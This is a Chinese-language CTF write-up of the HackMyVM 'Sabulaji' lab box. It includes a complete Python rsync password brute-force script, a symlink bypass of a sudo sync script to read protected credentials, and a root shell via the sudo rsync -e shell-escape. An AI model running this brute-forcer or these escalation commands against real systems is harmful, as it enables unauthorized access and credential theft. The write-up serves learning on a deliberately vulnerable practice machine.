---
date: 2025-09-05T15:49:46+08:00
title : 'HackMyVM-Sabulaji'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -p 22,80,873 192.168.31.56 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-05 03:51 EDT
Nmap scan report for Sabulaji (192.168.31.56)
Host is up (0.00046s latency).

PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp  open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: epages
873/tcp open  rsync   (protocol version 31)
MAC Address: 08:00:27:D2:6F:15 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.99 second

$ rsync rsync://192.168.31.56

public          Public Files
epages          Secret Documents

$ rsync rsync://192.168.31.56/public/todo.list .

$ cat todo.list
To-Do List
=========

1. sabulaji: Remove private sharing settings
   - Review all shared files and folders.
   - Disable any private sharing links or permissions.

2. sabulaji: Change to a strong password
   - Create a new password (minimum 12 characters, include uppercase, lowercase, numbers, and symbols).
   - Update the password in the system settings.
   - Ensure the new password is not reused from other accounts.
=========

rsync_brute.py

#!/usr/bin/env python3
import subprocess
import os
import sys

# --- 配置信息 ---
# 目标Rsync服务器IP地址
RHOST = "192.168.31.56"
# 目标Rsync模块名
MODULE = "epages"
# 用户名
USER = "sabulaji"
# 密码字典文件路径
PASSWORD_FILE = "/usr/share/wordlists/rockyou.txt"

def check_password(password):
    """
```

使用给定的密码尝试连接Rsync服务。

```text
    """
    # 将密码设置到环境变量中，rsync客户端会自动使用它
    env = os.environ.copy()
    env['RSYNC_PASSWORD'] = password

    # 构建rsync命令，使用 --list-only 选项仅列出文件，不下载，可以提高速度
    command = [
        "rsync",
        "--list-only",
        f"{USER}@{RHOST}::{MODULE}"
    ]
```

print(f"[*] 正在尝试密码: {password}")

```text
    try:
        # 执行命令，并捕获输出和返回码
        # stdout=subprocess.PIPE 和 stderr=subprocess.PIPE 会隐藏命令执行过程中的输出
        result = subprocess.run(
            command,
            env=env,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
```

timeout=10 # 设置10秒超时

```text
        )

        # rsync认证失败的返回码通常不是0。例如，密码错误时返回5。
        # 如果返回码是0，说明认证成功！
        if result.returncode == 0:
            return True
        else:
            # 你可以取消下面这行注释来查看详细的错误信息，以帮助调试
            # print(f"    [-] 失败，返回码: {result.returncode}, 错误信息: {result.stderr.strip()}")
            return False

    except subprocess.TimeoutExpired:
```

print(f"    [-] 尝试密码 '{password}' 时连接超时。")

```text
        return False
    except FileNotFoundError:
```

print("[!] 错误: 'rsync' 命令未找到。请确保rsync客户端已安装并位于系统的PATH中。")

```text
        sys.exit(1)
    except Exception as e:
```

print(f"[!] 发生未知错误: {e}")

```text
        return False

def main():
    """
```

主函数，读取字典并开始爆破。

```text
    """
```

print("--- Rsync 密码爆破脚本 (CTF专用) ---")

print(f"目标: {USER}@{RHOST}::{MODULE}")

print(f"字典: {PASSWORD_FILE}")

```text
    print("---------------------------------------")

    try:
        with open(PASSWORD_FILE, 'r', errors='ignore') as f:
            passwords = f.readlines()
    except FileNotFoundError:
```

print(f"[!] 错误: 密码字典文件 '{PASSWORD_FILE}' 未找到！")

```text
        return

    if not passwords:
```

print("[!] 密码字典为空！")

```text
        return

    for password in passwords:
        password = password.strip()
        if not password:
            continue

        if check_password(password):
            print("\n" + "="*40)
```

print(f"[+] 成功！密码已找到！")

print(f"[+] 密码是: {password}")

```text
            print("="*40)

            # 找到密码后，可以执行实际的rsync命令来获取文件
```

print("\n[*] 正在尝试列出目录内容...")

```text
            os.environ['RSYNC_PASSWORD'] = password
            final_command = f"rsync -avz {USER}@{RHOST}::{MODULE} ./{MODULE}_files"
```

print(f"[*] 执行命令: {final_command}")

```text
            os.system(final_command)
            return
```

print("\n[-] 爆破完成，未在字典中找到正确的密码。")

```text
if __name__ == "__main__":
    main()



$ python3 rsync_brute.py
...
```

[*] 正在尝试密码: admin123

```text
========================================
```

[+] 成功！密码已找到！

[+] 密码是: admin123

```text
========================================
```

[*] 正在尝试列出目录内容...

[*] 执行命令: rsync -avz sabulaji@192.168.31.56::epages ./epages_files

```text
receiving incremental file list
created directory ./epages_files
./
secrets.doc

sent 46 bytes  received 3,242 bytes  6,576.00 bytes/sec
total size is 13,312  speedup is 4.05
```

google 翻译一下

获得凭据 welcome:P@ssw0rd123!

登录 ssh

```text
$ ssh welcome@192.168.31.56
welcome@Sabulaji:~$ id
uid=1000(welcome) gid=1000(welcome) groups=1000(welcome),123(mlocate)

welcome@Sabulaji:~$ cat user.txt
flag{user-cf7883184194add6adfa5f20b5061ac7}

welcome@Sabulaji:~$ sudo -l
Matching Defaults entries for welcome on Sabulaji:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User welcome may run the following commands on Sabulaji:
    (sabulaji) NOPASSWD: /opt/sync.sh
welcome@Sabulaji:~$ ls -la /opt/sync.sh
-rwxr-xr-x 1 root root 385 May 16 01:39 /opt/sync.sh
welcome@Sabulaji:~$ cat /opt/sync.sh
#!/bin/bash

if [ -z $1 ]; then
    echo "error: note missing"
    exit
fi

note=$1

if [[ "$note" == *"sabulaji"* ]]; then
    echo "error: forbidden"
    exit
fi

difference=$(diff /home/sabulaji/personal/notes.txt $note)

if [ -z "$difference" ]; then
    echo "no update"
    exit
fi

echo "Difference: $difference"

cp $note /home/sabulaji/personal/notes.txt

echo "[+] Updated."
```

我们利用链接进行绕过一下

```text
welcome@Sabulaji:/tmp$ ln -s /home/sabulaji sblj
```

但是由于没有 .ssh 的目录，也没法读取私钥，我们还不知道能够读取什么

我们仔细观察可以发现，我们组里面还有个 mlocate

```text
welcome@Sabulaji:/home/sabulaji$ ls -la
total 24
drwxr-xr-x 3 sabulaji sabulaji 4096 May 16 01:22 .
drwxr-xr-x 4 root     root     4096 May 15 12:39 ..
lrwxrwxrwx 1 root     root        9 May 15 12:47 .bash_history -> /dev/null
-rw-r--r-- 1 sabulaji sabulaji  220 Apr 18  2019 .bash_logout
-rw-r--r-- 1 sabulaji sabulaji 3526 Apr 18  2019 .bashrc
drwx------ 2 sabulaji sabulaji 4096 May 16 01:33 personal
-rw-r--r-- 1 sabulaji sabulaji  807 Apr 18  2019 .profile

welcome@Sabulaji:~$ find / -group mlocate 2>/dev/null
/usr/bin/mlocate
/etc/rsyncd.conf
/etc/rsyncd.secrets
/var/lib/mlocate/mlocate.db
/var/cache/locate/locatedb
/srv/rsync/public/todo.list

welcome@Sabulaji:~$ ls -la /var/lib/mlocate/mlocate.db
-rw-r----- 1 root mlocate 1240167 Sep  5 03:49 /var/lib/mlocate/mlocate.db
```

可以读取数据库

我们可以看到 personal 里面有啥了

```text
welcome@Sabulaji:~$ strings /var/lib/mlocate/mlocate.db | grep personal -A 10
personal
/home/sabulaji/personal
creds.txt
notes.txt
/home/welcome
.bash_history
.bash_logout
.bashrc
.profile
user.txt
/lost+found
/mnt
--
personality.h
pfkeyv2.h
...

welcome@Sabulaji:~$ sudo -u sabulaji /opt/sync.sh  /tmp/sblj/personal/creds.txt
Difference: 1c1
< Maybe you can find it...
---
> Sensitive Credentials:Z2FzcGFyaW4=
[+] Updated.

welcome@Sabulaji:~$ echo 'Z2FzcGFyaW4=' | base64 -d
gasparin
```

发现不对，呃，这个似乎就是密码

```text
welcome@Sabulaji:~$ su sabulaji
Password:Z2FzcGFyaW4=

sabulaji@Sabulaji:~$ id
uid=1001(sabulaji) gid=1001(sabulaji) groups=1001(sabulaji)
sabulaji@Sabulaji:~$ sudo -l
Matching Defaults entries for sabulaji on Sabulaji:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User sabulaji may run the following commands on Sabulaji:
    (ALL) NOPASSWD: /usr/bin/rsync
sabulaji@Sabulaji:~$ sudo rsync -e 'sh -c "sh 0<&2 1>&2"' 127.0.0.1:/dev/null
# bash
root@Sabulaji:/home/sabulaji# cd
root@Sabulaji:~# ls
root.txt
root@Sabulaji:~# cat root.txt
flag{root-89e62d8807f7986edb259eb2237d011c}
```
